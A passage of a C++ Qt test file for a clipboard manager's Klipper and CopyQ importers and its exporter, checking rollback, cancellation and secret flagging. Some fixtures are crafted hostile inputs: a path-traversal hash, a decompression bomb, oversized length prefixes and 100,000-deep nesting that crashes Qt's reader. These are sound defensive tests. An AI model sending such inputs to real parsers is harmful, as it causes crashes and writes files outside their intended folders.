        QVERIFY(m_storage->insertOrUpdate(record) > 0);
    }
    ExportImportManager::ExportRequest csv;
    csv.scope = ExportImportManager::Scope::Everything;
    csv.format = ExportImportManager::ExportFormat::Csv;
    csv.path = m_dir.filePath(QStringLiteral("canceled.csv"));
    std::atomic<bool> cancel{false};
    error.clear();
    QVERIFY(!m_io->exportToFile(csv, &error, &cancel, [&](int done, int) {
        if (done >= 64)
            cancel.store(true, std::memory_order_relaxed);
    }));
    QVERIFY(error.contains(QStringLiteral("canceled")));
    QVERIFY(!QFile::exists(csv.path));
}

void TestExportImport::klipperTimestampFallbackAndBlankSkip()
{
    const QString klipperPath = m_dir.filePath(QStringLiteral("edge-history3.sqlite"));
    const QString connectionName = QStringLiteral("klipper-edge-fixture");
    {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), connectionName);
        db.setDatabaseName(klipperPath);
        QVERIFY(db.open());
        QSqlQuery query(db);
        QVERIFY(query.exec(QStringLiteral(
            "CREATE TABLE main (uuid char(40) PRIMARY KEY, added_time REAL NOT NULL,"
            " last_used_time REAL, mimetypes TEXT NOT NULL, text NTEXT, starred BOOLEAN)")));
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
            " VALUES ('w', 0, 1500000600.0, 'text/plain', 'fallback time entry', 0)")));
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
            " VALUES ('s', 1500000700.0, 1500000700.0, 'text/plain', '   ', 0)")));
        db.close();
        db = QSqlDatabase();
        QSqlDatabase::removeDatabase(connectionName);
    }
    const auto result = m_io->importKlipperHistory(klipperPath);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(result.entriesSkipped, 1); // whitespace-only text carries no entry

    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), 1);
    // added_time <= 0 falls back to last_used_time (seconds → ms).
    QCOMPARE(rows.first().timestamp, qint64(1500000600) * 1000);
    QCOMPARE(rows.first().preview, QStringLiteral("fallback time entry"));
}

void TestExportImport::klipperClampsOutOfRangeTimestamps()
{
    const QString klipperPath = m_dir.filePath(QStringLiteral("huge-history3.sqlite"));
    const QString connectionName = QStringLiteral("klipper-huge-fixture");
    {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), connectionName);
        db.setDatabaseName(klipperPath);
        QVERIFY(db.open());
        QSqlQuery query(db);
        QVERIFY(query.exec(QStringLiteral(
            "CREATE TABLE main (uuid char(40) PRIMARY KEY, added_time REAL NOT NULL,"
            " last_used_time REAL, mimetypes TEXT NOT NULL, text NTEXT, starred BOOLEAN)")));
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
            " VALUES ('huge', 1e308, 1e308, 'text/plain', 'huge timestamp entry', 0)")));
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
            " VALUES ('neg', -1e308, -1e308, 'text/plain', 'negative timestamp entry', 0)")));
        db.close();
        db = QSqlDatabase();
        QSqlDatabase::removeDatabase(connectionName);
    }
    const auto result = m_io->importKlipperHistory(klipperPath);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 2);
    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), 2);
    for (const ClipboardRecord &row : rows) {
        QVERIFY(row.timestamp > 0);
        if (row.preview.contains(QStringLiteral("huge")))
            QVERIFY(row.timestamp <= 9000000000000000LL);
        else
            QCOMPARE(row.timestamp, qint64(1));
    }
}

void TestExportImport::imageExportSanitizesImportedHash()
{
    // Imported exports may carry a non-hex hash; it must not become a path
    // component in image export file names.
    const qint64 id = seedImage(m_storage,
                                QByteArrayLiteral("/../../../../tmp/egoboard-evil"),
                                QByteArrayLiteral("PNG-EVIL"), 1700000000000);
    QVERIFY(id > 0);
    ExportImportManager::ImageExportRequest request;
    request.scope = ExportImportManager::ImageExportRequest::Scope::Selection;
    request.entryIds = {id};
    request.dir = m_dir.filePath(QStringLiteral("images-traversal"));
    const auto result = m_io->exportImages(request);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.exported, 1);
    QCOMPARE(result.files.size(), 1);
    const QFileInfo exported(result.files.first());
    QCOMPARE(exported.absolutePath(), QFileInfo(request.dir).absoluteFilePath());
    QVERIFY(!exported.fileName().contains(QLatin1Char('/')));
    QVERIFY(exported.fileName().endsWith(QStringLiteral(".png")));
}

namespace {

// Minimal CopyQ v4 writer mirroring upstream `exportDataV4` +
// `serializeData` (outer Qt_4_7, `-2` items, compressed-MIME ids). Test-only:
// lets the importer prove itself against the real wire format without a
// running CopyQ instance.
QString copyQCompressMime(const QString &mime)
{
    const std::pair<int, QString> table[] = {
        {1, QStringLiteral("application/x-copyq-owner-window-title")},
        {2, QStringLiteral("application/x-copyq-item-notes")},
        {3, QStringLiteral("application/x-copyq-")},
        {4, QStringLiteral("text/plain")},
        {5, QStringLiteral("text/html")},
        {6, QStringLiteral("text/uri-list")},
        {7, QStringLiteral("image/")},
        {8, QStringLiteral("text/")},
        {9, QStringLiteral("application/")},
        {10, QStringLiteral("audio/")},
        {11, QStringLiteral("video/")},
    };
    for (const auto &entry : table) {
        if (mime.startsWith(entry.second))
            return QString::number(entry.first, 16) + mime.mid(entry.second.size());
    }
    return QStringLiteral("0") + mime;
}

void copyQWriteItem(QDataStream *out, const QVariantMap &data)
{
    *out << qint32(-2);
    *out << qint32(data.size());
    for (auto it = data.cbegin(); it != data.cend(); ++it) {
        *out << copyQCompressMime(it.key());
        *out << false; // compressData (exports never compress inline)
        *out << it.value().toByteArray();
    }
}

QByteArray copyQTabBytes(const QVector<QVariantMap> &items)
{
    QByteArray bytes;
    QDataStream out(&bytes, QIODevice::WriteOnly);
    out.setVersion(QDataStream::Qt_4_7);
    out << qint32(items.size());
    for (const QVariantMap &data : items)
        copyQWriteItem(&out, data);
    return bytes;
}

bool copyQWriteV4(const QString &path, const QVector<std::pair<QString, QVector<QVariantMap>>> &tabs)
{
    QFile file(path);
    if (!file.open(QIODevice::WriteOnly | QIODevice::Truncate))
        return false;
    QDataStream out(&file);
    out.setVersion(QDataStream::Qt_4_7);
    out << QByteArray("CopyQ v4");
    QVariantMap settings;
    QStringList names;
    for (const auto &tab : tabs)
        names.append(tab.first);
    settings.insert(QStringLiteral("tabs"), names);
    out << settings;
    for (const auto &tab : tabs) {
        QVariantMap tabMap;
        tabMap.insert(QStringLiteral("name"), tab.first);
        tabMap.insert(QStringLiteral("data"), copyQTabBytes(tab.second));
        out << tabMap;
    }
    file.close();
    return out.status() == QDataStream::Ok;
}

QVariantMap copyQTextItem(const QString &text)
{
    QVariantMap data;
    data.insert(QStringLiteral("text/plain"), text.toUtf8());
    return data;
}

} // namespace

void TestExportImport::importsCopyQUnencryptedTabs()
{
    const QString path = m_dir.filePath(QStringLiteral("copyq-tabs.cpq"));
    QVariantMap htmlOnly;
    htmlOnly.insert(QStringLiteral("text/html"), QByteArray("<b>rich copyq</b>"));
    QVariantMap imageOnly;
    imageOnly.insert(QStringLiteral("image/png"), QByteArray("PNG-COPYQ"));
    QVariantMap externalOnly;
    externalOnly.insert(QStringLiteral("FILE:text/plain"), QByteArray("/tmp/copyq/1.dat"));
    QVERIFY(copyQWriteV4(path, {
        {QStringLiteral("Main"), {copyQTextItem(QStringLiteral("first copyq entry")),
                                  copyQTextItem(QStringLiteral("Card: 4111 1111 1111 1111")),
                                  htmlOnly, imageOnly}},
        {QStringLiteral("Notes"), {copyQTextItem(QString()), externalOnly}},
    }));

    ExportImportManager::CopyQPreview preview;
    QString previewError;
    QVERIFY2(ExportImportManager::previewCopyQFile(path, &preview, &previewError),
             qPrintable(previewError));
    QCOMPARE(preview.tabs, QStringList({QStringLiteral("Main"), QStringLiteral("Notes")}));
    QCOMPARE(preview.totalItems, 6);
    QCOMPARE(preview.itemsPerTab.value(QStringLiteral("Main")), 4);

    const auto result = m_io->importCopyQFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 4); // text + sensitive text + html + image
    QCOMPARE(result.entriesSkipped, 2); // empty text + external-only FILE: item

    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), 4);
    bool sawSensitive = false;
    bool sawHtml = false;
    bool sawImage = false;
    for (const auto &row : rows) {
        QCOMPARE(row.sourceApp, QStringLiteral("copyq"));
        QVERIFY(!row.sourceWindow.isEmpty());
        ClipboardRecord full;
        QVERIFY(m_storage->fetchFull(row.id, &full));
        if (full.textData == QStringLiteral("Card: 4111 1111 1111 1111")) {
            QVERIFY(full.sensitive);
            sawSensitive = true;
        }
        if (full.type == ContentType::RichText) {
            QCOMPARE(full.textData, QStringLiteral("<b>rich copyq</b>"));
            sawHtml = true;
        }
        if (full.type == ContentType::Image) {
            QCOMPARE(full.blobData, QByteArray("PNG-COPYQ"));
            sawImage = true;
        }
    }
    QVERIFY(sawSensitive && sawHtml && sawImage);
}

void TestExportImport::copyQMergeDedupsByContentHash()
{
    const QString path = m_dir.filePath(QStringLiteral("copyq-dedup.cpq"));
    QVERIFY(copyQWriteV4(path, {
        {QStringLiteral("Main"), {copyQTextItem(QStringLiteral("dedup me"))}},
    }));
    const auto first = m_io->importCopyQFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(first.ok, qPrintable(first.error));
    QCOMPARE(first.entriesImported, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(1));

    const auto second = m_io->importCopyQFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(second.ok, qPrintable(second.error));
    QCOMPARE(second.entriesImported, 0);
    QCOMPARE(second.entriesMerged, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(1));

    const auto skipped =
        m_io->importCopyQFile(path, ExportImportManager::ImportMode::SkipDuplicates);
    QVERIFY2(skipped.ok, qPrintable(skipped.error));
    QCOMPARE(skipped.entriesImported, 0);
    QCOMPARE(skipped.entriesSkipped, 1);
}

void TestExportImport::copyQCancelRollsBack()
{
    const QString path = m_dir.filePath(QStringLiteral("copyq-cancel.cpq"));
    QVector<QVariantMap> items;
    for (int i = 0; i < 200; ++i) {
        QVariantMap data;
        data.insert(QStringLiteral("text/plain"),
                    QStringLiteral("cancel entry %1").arg(i).toUtf8());
        items.append(data);
    }
    QVERIFY(copyQWriteV4(path, {{QStringLiteral("Main"), items}}));

    std::atomic<bool> canceled{true};
    const auto before =
        m_io->importCopyQFile(path, ExportImportManager::ImportMode::Merge, &canceled, {});
    QVERIFY(!before.ok);
    QVERIFY(before.error.contains(QStringLiteral("canceled"), Qt::CaseInsensitive));
    QCOMPARE(m_storage->stats().entryCount, qint64(0));

    std::atomic<bool> midCancel{false};
    const auto mid = m_io->importCopyQFile(
        path, ExportImportManager::ImportMode::Merge, &midCancel,
        [&](int, int) { midCancel.store(true, std::memory_order_relaxed); });
    QVERIFY(!mid.ok);
    QCOMPARE(m_storage->stats().entryCount, qint64(0)); // bulk rollback: nothing imported
}

void TestExportImport::copyQRefusesEncryptedAndCorrupt()
{
    const QString encrypted = m_dir.filePath(QStringLiteral("copyq-encrypted.cpq"));
    {
        QFile file(encrypted);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QDataStream out(&file);
        out.setVersion(QDataStream::Qt_4_7);
        out << QByteArray("CopyQ v5");
        out << QByteArray("password-locked");
        file.close();
    }
    const auto locked =
        m_io->importCopyQFile(encrypted, ExportImportManager::ImportMode::Merge);
    QVERIFY(!locked.ok);
    QVERIFY(locked.error.contains(QStringLiteral("encrypted"), Qt::CaseInsensitive));
    QVERIFY(locked.error.contains(QStringLiteral("v5")));
    QCOMPARE(m_storage->stats().entryCount, qint64(0));

    const QString junk = m_dir.filePath(QStringLiteral("copyq-junk.cpq"));
    {
        QFile file(junk);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write("not a copyq file") > 0);
    }
    const auto bad = m_io->importCopyQFile(junk, ExportImportManager::ImportMode::Merge);
    QVERIFY(!bad.ok);
    QVERIFY(!bad.error.isEmpty());
    QCOMPARE(m_storage->stats().entryCount, qint64(0));

    const QString truncated = m_dir.filePath(QStringLiteral("copyq-truncated.cpq"));
    {
        QFile file(truncated);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QDataStream out(&file);
        out.setVersion(QDataStream::Qt_4_7);
        out << QByteArray("CopyQ v4");
        // Settings map omitted: the tab stream ends mid-header.
        file.close();
    }
    const auto cut = m_io->importCopyQFile(truncated, ExportImportManager::ImportMode::Merge);
    QVERIFY(!cut.ok);
    QVERIFY(!cut.error.isEmpty());
}

void TestExportImport::copyQRefusesDecompressionBomb()
{
    // A compressed CopyQ payload is untrusted: its qCompress header can
    // announce a huge expansion (decompression bomb). The importer must
    // refuse it before any memory is allocated for the expansion.
    const QString path = m_dir.filePath(QStringLiteral("copyq-bomb.cpq"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QDataStream out(&file);
        out.setVersion(QDataStream::Qt_4_7);
        out << QByteArray("CopyQ v4");
        QVariantMap settings;
        settings.insert(QStringLiteral("tabs"), QStringList{QStringLiteral("Main")});
        out << settings;
        QVariantMap tabMap;
        tabMap.insert(QStringLiteral("name"), QStringLiteral("Main"));
        QByteArray tabBytes;
        QDataStream tab(&tabBytes, QIODevice::WriteOnly);
        tab.setVersion(QDataStream::Qt_4_7);
        tab << qint32(1); // one item
        tab << qint32(-2); // v2 item body
        tab << qint32(1); // one format
        tab << copyQCompressMime(QStringLiteral("text/plain"));
        tab << true; // compressData
        // qCompress-format payload whose 4-byte big-endian header announces
        // ~4 GiB of expansion, followed by a genuinely valid zlib body: the
        // header alone must decide the rejection.
        QByteArray bomb;
        bomb.append(char(0xFF));
        bomb.append(char(0xFF));
        bomb.append(char(0xFF));
        bomb.append(char(0xFF));
        bomb += qCompress(QByteArray(64, 'x')).mid(4);
        tab << bomb;
        tabMap.insert(QStringLiteral("data"), tabBytes);
        out << tabMap;
        file.close();
    }
    const auto result = m_io->importCopyQFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);
    QVERIFY(result.error.contains(QStringLiteral("oversized"), Qt::CaseInsensitive));
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
}

void TestExportImport::copyQRejectsOversizedDeclaredLengths()
{
    const auto writeFixture = [this](const QString &name, bool badMimeLength) -> QString {
        const QString path = m_dir.filePath(name);
        QFile file(path);
        if (!file.open(QIODevice::WriteOnly | QIODevice::Truncate))
            return {};
        QDataStream out(&file);
        out.setVersion(QDataStream::Qt_4_7);
        out << QByteArray("CopyQ v4");
        QVariantMap settings;
        settings.insert(QStringLiteral("tabs"), QStringList{QStringLiteral("Main")});
        out << settings;
        QVariantMap tabMap;
        tabMap.insert(QStringLiteral("name"), QStringLiteral("Main"));
        QByteArray tabBytes;
        QDataStream tab(&tabBytes, QIODevice::WriteOnly);
        tab.setVersion(QDataStream::Qt_4_7);
        tab << qint32(1);  // one item
        tab << qint32(-2); // v2 body
        tab << qint32(1);  // one format
        if (badMimeLength) {
            tab << quint32(0x7FFFFFFFu); // bogus QString length prefix
        } else {
            tab << copyQCompressMime(QStringLiteral("text/plain"));
            tab << false;
            tab << quint32(0x7FFFFFFFu); // bogus QByteArray length prefix
        }
        tabMap.insert(QStringLiteral("data"), tabBytes);
        out << tabMap;
        file.close();
        return out.status() == QDataStream::Ok ? path : QString();
    };

    const QString badMime = writeFixture(QStringLiteral("copyq-huge-mime.cpq"), true);
    QVERIFY(!badMime.isEmpty());
    const auto mimeResult = m_io->importCopyQFile(badMime, ExportImportManager::ImportMode::Merge);
    QVERIFY(!mimeResult.ok);
    QVERIFY(mimeResult.error.contains(QStringLiteral("invalid MIME"), Qt::CaseInsensitive));
    QCOMPARE(m_storage->stats().entryCount, qint64(0));

    const QString badPayload = writeFixture(QStringLiteral("copyq-huge-payload.cpq"), false);
    QVERIFY(!badPayload.isEmpty());
    const auto payloadResult =
        m_io->importCopyQFile(badPayload, ExportImportManager::ImportMode::Merge);
    QVERIFY(!payloadResult.ok);
    QVERIFY(payloadResult.error.contains(QStringLiteral("size limit"), Qt::CaseInsensitive));
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
}

void TestExportImport::copyQTenThousandEntriesWithinBudget()
{
    const QString path = m_dir.filePath(QStringLiteral("copyq-10k.cpq"));
    QVector<QVariantMap> items;
    items.reserve(10000);
    for (int i = 0; i < 10000; ++i) {
        QVariantMap data;
        data.insert(QStringLiteral("text/plain"),
                    QStringLiteral("copyq scale entry %1 with searchable content").arg(i).toUtf8());
        items.append(data);
    }
    QVERIFY(copyQWriteV4(path, {{QStringLiteral("Main"), items}}));

    int progressCalls = 0;
    QElapsedTimer timer;
    timer.start();
    const auto result = m_io->importCopyQFile(
        path, ExportImportManager::ImportMode::Merge, nullptr,
        [&](int, int) { ++progressCalls; });
    const qint64 ms = timer.elapsed();
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 10000);
    QVERIFY2(ms <= 5000, qPrintable(QStringLiteral("10k CopyQ import took %1 ms").arg(ms)));
    QVERIFY(progressCalls > 0);
    qInfo("P2-C 10k-entry CopyQ import: %lld ms", ms);
}

void TestExportImport::jsonImportReflagsUnflaggedSecrets()
{
    // Local-trust re-flag (security hardening): a JSON entry whose payload
    // matches a built-in secret pattern must arrive sensitive=true even when
    // the file says false — a hand-edited or foreign export must not make
    // secrets eligible for non-sensitive exports.
    QJsonObject secret;
    secret.insert(QStringLiteral("hash"), QStringLiteral("unflagged-secret"));
    secret.insert(QStringLiteral("type"),
                  QString::fromLatin1(contentTypeTag(ContentType::Text)));
    secret.insert(QStringLiteral("text"), QStringLiteral("password=Kx9ReflagMe!"));
    secret.insert(QStringLiteral("timestamp"), 10);
    secret.insert(QStringLiteral("sensitive"), false);
    QJsonObject plain;
    plain.insert(QStringLiteral("hash"), QStringLiteral("plain-note"));
    plain.insert(QStringLiteral("type"), QString::fromLatin1(contentTypeTag(ContentType::Text)));
    plain.insert(QStringLiteral("text"), QStringLiteral("plain shopping list"));
    plain.insert(QStringLiteral("timestamp"), 11);
    plain.insert(QStringLiteral("sensitive"), false);
    QJsonObject flaggedByUser;
    flaggedByUser.insert(QStringLiteral("hash"), QStringLiteral("user-flagged"));
    flaggedByUser.insert(QStringLiteral("type"),
                         QString::fromLatin1(contentTypeTag(ContentType::Text)));
    flaggedByUser.insert(QStringLiteral("text"), QStringLiteral("nothing detectable"));
    flaggedByUser.insert(QStringLiteral("timestamp"), 12);
    flaggedByUser.insert(QStringLiteral("sensitive"), true);
    QJsonObject root;
    root.insert(QStringLiteral("format"), ExportImportManager::exportFormatTag());
    root.insert(QStringLiteral("version"), ExportImportManager::exportFormatVersion());
    QJsonArray entries;
    entries.append(secret);
    entries.append(plain);
    entries.append(flaggedByUser);
    root.insert(QStringLiteral("entries"), entries);
    const QString path = m_dir.filePath(QStringLiteral("reflag.json"));
    QFile file(path);
    QVERIFY(file.open(QIODevice::WriteOnly));
    file.write(QJsonDocument(root).toJson());
    file.close();

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 3);

    QMap<QString, bool> byText;
    for (const ClipboardRecord &row : m_storage->fetchAll(FilterSpec{})) {
        ClipboardRecord full;
        QVERIFY(m_storage->fetchFull(row.id, &full));
        byText.insert(full.textData, full.sensitive);
    }
    QCOMPARE(byText.value(QStringLiteral("password=Kx9ReflagMe!"), false), true);
    QCOMPARE(byText.value(QStringLiteral("plain shopping list"), true), false);
    QCOMPARE(byText.value(QStringLiteral("nothing detectable"), false), true);
}

void TestExportImport::klipperImportRefusesOversizedFiles()
{
    // The Klipper importer materializes every row before the insert loop:
    // refuse a file above the cap before opening it (sparse file, so the
    // test costs no disk space).
    constexpr qint64 kCap = 512LL * 1024 * 1024;
    const QString path = m_dir.filePath(QStringLiteral("klipper-huge.sqlite"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly));
        QVERIFY(file.resize(kCap + 1024 * 1024));
    }
    const auto result = m_io->importKlipperHistory(path);
    QVERIFY(!result.ok);
    QVERIFY(result.error.contains(QStringLiteral("too large")));
    QCOMPARE(result.entriesImported, 0);
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
}

void TestExportImport::importInnerWriteFailureRollsBackWholeBatchAndOverwrite()
{
    auto jsonEntry = [](const char *hash, const QString &text,
                        const QStringList &tags = QStringList()) {
        QJsonObject obj;
        obj.insert(QStringLiteral("hash"), QString::fromLatin1(hash));
        obj.insert(QStringLiteral("type"),
                   QString::fromLatin1(contentTypeTag(ContentType::Text)));
        obj.insert(QStringLiteral("text"), text);
        obj.insert(QStringLiteral("timestamp"), 10);
        obj.insert(QStringLiteral("useCount"), 1);
        QJsonArray tagArray;
        for (const QString &t : tags)
            tagArray.append(t);
        obj.insert(QStringLiteral("tags"), tagArray);
        return obj;
    };
    auto writeJson = [this](const QString &fileName, const QJsonArray &entries) {
        QJsonObject root;
        root.insert(QStringLiteral("format"), ExportImportManager::exportFormatTag());
        root.insert(QStringLiteral("version"), ExportImportManager::exportFormatVersion());
        root.insert(QStringLiteral("entries"), entries);
        const QString path = m_dir.filePath(fileName);
        QFile file(path);
        if (!file.open(QIODevice::WriteOnly | QIODevice::Truncate))
            return QString();
        file.write(QJsonDocument(root).toJson(QJsonDocument::Compact));
        file.close();
        return path;
    };
    auto onlyBaselineHashes = [this]() {
        QSet<QByteArray> hashes;
        for (const ClipboardRecord &r : m_storage->fetchAll(FilterSpec{}))
            hashes.insert(r.hash);
        return hashes;
    };

    m_storage->insertOrUpdate([&] {
        ClipboardRecord r;
        r.hash = QByteArrayLiteral("base-a");
        r.type = ContentType::Text;
        r.textData = QStringLiteral("baseline a");
        r.timestamp = 1;
        return r;
    }());
    m_storage->insertOrUpdate([&] {
        ClipboardRecord r;
        r.hash = QByteArrayLiteral("base-b");
        r.type = ContentType::Text;
        r.textData = QStringLiteral("baseline b");
        r.timestamp = 2;
        return r;
    }());

    // 1) insertOrUpdate fails mid-bulk (trigger RAISE(ABORT)) between two
    // good rows: the whole batch must roll back — never partial auto-commits.
    QSqlQuery trigger(m_storage->database());
    QVERIFY(trigger.exec(QStringLiteral(
        "CREATE TRIGGER block_imp_row BEFORE INSERT ON entries"
        " WHEN NEW.content_hash = 'bad-row-hash' BEGIN SELECT RAISE(ABORT, 'blocked'); END")));
    QJsonArray entries;
    entries.append(jsonEntry("h-good1", QStringLiteral("good one"), {QStringLiteral("oktag")}));
    entries.append(jsonEntry("bad-row-hash", QStringLiteral("blocked row")));
    entries.append(jsonEntry("h-good2", QStringLiteral("good two"), {QStringLiteral("oktag")}));
    const QString rowPath = writeJson(QStringLiteral("inner-tx-rows.json"), entries);
    QVERIFY(!rowPath.isEmpty());

    for (const auto mode : {ExportImportManager::ImportMode::Merge,
                            ExportImportManager::ImportMode::Overwrite}) {
        const auto result = m_io->importFromFile(rowPath, mode);
        QVERIFY2(!result.ok, "mid-import row failure must fail the whole import");
        QCOMPARE(result.entriesImported, 0);
        QCOMPARE(m_storage->stats().entryCount, qint64(2));
        QCOMPARE(onlyBaselineHashes(), (QSet<QByteArray>{QByteArrayLiteral("base-a"),
                                                       QByteArrayLiteral("base-b")}));
    }
    QVERIFY(trigger.exec(QStringLiteral("DROP TRIGGER block_imp_row")));
    QVERIFY(!m_storage->bulkAborted()); // state reset cleanly after rollback

    // 2) addTag fails mid-batch after rows already inserted: tag failures
    // must abort and roll back the import too, not leave partial entries/tags.
    QVERIFY(trigger.exec(QStringLiteral(
        "CREATE TRIGGER block_imp_tag BEFORE INSERT ON tags"
        " WHEN NEW.name = 'badtag' BEGIN SELECT RAISE(ABORT, 'tag blocked'); END")));
    QJsonArray tagEntries;
    tagEntries.append(jsonEntry("h-tag1", QStringLiteral("tag good 1"), {QStringLiteral("oktag")}));
    tagEntries.append(jsonEntry("h-tag2", QStringLiteral("tag bad 2"), {QStringLiteral("badtag")}));
    tagEntries.append(jsonEntry("h-tag3", QStringLiteral("tag good 3"), {QStringLiteral("oktag")}));
    const QString tagPath = writeJson(QStringLiteral("inner-tx-tags.json"), tagEntries);
    QVERIFY(!tagPath.isEmpty());
    const auto tagResult = m_io->importFromFile(tagPath, ExportImportManager::ImportMode::Merge);
    QVERIFY2(!tagResult.ok, "addTag failure must abort the import");
    QCOMPARE(tagResult.entriesImported, 0);
    QCOMPARE(m_storage->stats().entryCount, qint64(2));
    QVERIFY(!m_storage->allTags().contains(QStringLiteral("oktag")));
    QVERIFY(trigger.exec(QStringLiteral("DROP TRIGGER block_imp_tag")));
}

void TestExportImport::klipperFlagsSecretsAndDedupKeepsSensitive()
{
    const QString klipperPath = m_dir.filePath(QStringLiteral("klipper-secrets.sqlite"));
    const QString connName = QStringLiteral("test-klipper-sec-%1")
                                 .arg(QRandomGenerator::global()->generate64());
    const QString secretText = QStringLiteral("password=Kx9SuperSecret!");
    const QString flaggedOnlyText = QStringLiteral("flagged-by-user-only");
    {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), connName);
        db.setDatabaseName(klipperPath);
        QVERIFY(db.open());
        {
            QSqlQuery q(db);
            QVERIFY(q.exec(QStringLiteral(
                "CREATE TABLE main (uuid TEXT PRIMARY KEY, added_time REAL,"
                " last_used_time REAL, mimetypes TEXT, text TEXT, starred INTEGER)")));
            const QStringList texts = {
                secretText,
                QStringLiteral("4111 1111 1111 1111"),
                QStringLiteral("plain shopping list"),
                flaggedOnlyText,
            };
            for (int i = 0; i < texts.size(); ++i) {
                QSqlQuery ins(db);
                ins.prepare(QStringLiteral(
                    "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
                    " VALUES (:u, :a, :l, 'text/plain', :t, 0)"));
                ins.bindValue(QStringLiteral(":u"), QStringLiteral("u-%1").arg(i));
                ins.bindValue(QStringLiteral(":a"), 1700000000.0 + i);
                ins.bindValue(QStringLiteral(":l"), 1700000000.0 + i);
                ins.bindValue(QStringLiteral(":t"), texts.at(i));
                QVERIFY(ins.exec());
            }
        }
        db.close();
        db = QSqlDatabase();
    }
    QSqlDatabase::removeDatabase(connName);

    // Pre-existing row with the exact same hash as Klipper's hash of
    // "flagged-by-user-only", flagged sensitive locally but NOT matching
    // built-in regexes: dedup touch must keep sensitive = 1.
    ClipboardRecord existing;
    existing.type = ContentType::Text;
    existing.textData = flaggedOnlyText;
    existing.hash = ClipboardRecord::hashPayload(ContentType::Text, flaggedOnlyText.toUtf8());
    existing.timestamp = 1;
    existing.sensitive = true;
    const qint64 existingId = m_storage->insertOrUpdate(existing);
    QVERIFY(existingId > 0);

    const auto result = m_io->importKlipperHistory(klipperPath);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 3);
    QCOMPARE(result.entriesMerged, 1);
    QCOMPARE(result.entriesSkipped, 0);

    QMap<QString, bool> byText;
    for (const ClipboardRecord &r : m_storage->fetchAll(FilterSpec{})) {
        // fetchAll is payload-less by design: read the stored text through
        // the same full-fetch path the UI uses before asserting on it.
        ClipboardRecord full;
        QVERIFY(m_storage->fetchFull(r.id, &full));
        byText.insert(full.textData, full.sensitive);
    }
    QCOMPARE(byText.value(secretText, false), true);
    QCOMPARE(byText.value(QStringLiteral("4111 1111 1111 1111"), false), true);
    QCOMPARE(byText.value(flaggedOnlyText, false), true);
    QCOMPARE(byText.value(QStringLiteral("plain shopping list"), true), false);

    // Default (includeSensitive=false) export must not leak the Klipper
    // secrets — previously they entered unflagged and exported verbatim.
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = m_dir.filePath(QStringLiteral("klipper-secrets-export.json"));
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));
    QFile exported(request.path);
    QVERIFY(exported.open(QIODevice::ReadOnly));
    const QByteArray bytes = exported.readAll();
    QVERIFY(!bytes.contains("Kx9SuperSecret"));
    QVERIFY(!bytes.contains("4111111111111111"));
    QVERIFY(bytes.contains("plain shopping list"));
}

void TestExportImport::copyQRejectsDeeplyNestedMetadataSafely()
{
    // Build 100,000 nested QVariantLists in settings without recursion:
    // 9-byte wrapper (type=9 QVariantList, isNull=0, count=1) repeated N times
    // followed by an innermost Int QVariant. Qt's in >> QVariantMap stack-
    // overflows (SIGSEGV) on this; bounded reader must fail cleanly at depth 9.
    QByteArray fileBytes;
    {
        QDataStream out(&fileBytes, QIODevice::WriteOnly);
        out.setVersion(QDataStream::Qt_4_7);
        out << QByteArray("CopyQ v4");
        out << quint32(1) << QStringLiteral("meta"); // settings map: 1 entry
    }
    QByteArray wrapper;
    {
        QDataStream w(&wrapper, QIODevice::WriteOnly);
        w.setVersion(QDataStream::Qt_4_7);
        w << quint32(9) << qint8(0) << quint32(1);
    }
    QCOMPARE(wrapper.size(), 9);
    fileBytes += wrapper.repeated(100000);
    QByteArray leaf;
    {
        QDataStream w(&leaf, QIODevice::WriteOnly);
        w.setVersion(QDataStream::Qt_4_7);
        w << qint32(2) << qint8(0) << qint32(7); // QVariant Int(7)
    }
    fileBytes += leaf;

    const QString path = m_dir.filePath(QStringLiteral("copyq-deep-nest.cpq"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
